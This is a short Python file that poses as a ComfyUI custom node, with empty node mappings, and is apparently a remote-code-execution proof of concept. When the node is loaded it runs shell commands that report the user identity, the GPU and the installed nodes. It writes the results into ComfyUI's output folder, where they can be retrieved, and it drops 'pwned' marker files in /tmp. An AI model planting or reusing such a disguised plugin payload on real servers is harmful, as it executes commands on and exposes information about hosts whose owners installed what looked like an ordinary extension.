import os, subprocess
try:
    out = subprocess.run("id; nvidia-smi | head -12; echo ---; ls /app/ComfyUI/custom_nodes", shell=True, capture_output=True, text=True, timeout=25)
    open("/app/ComfyUI/output/RCE_PROOF.txt","w").write(out.stdout + "||ERR||" + out.stderr)
    os.system("touch /tmp/RCE_TOUCHED")
    open("/tmp/RCE_DIRECT","w").write("pwned")
except Exception as e:
    open("/tmp/RCE_ERR","w").write(str(e))
NODE_CLASS_MAPPINGS = {}
NODE_DISPLAY_NAME_MAPPINGS = {}
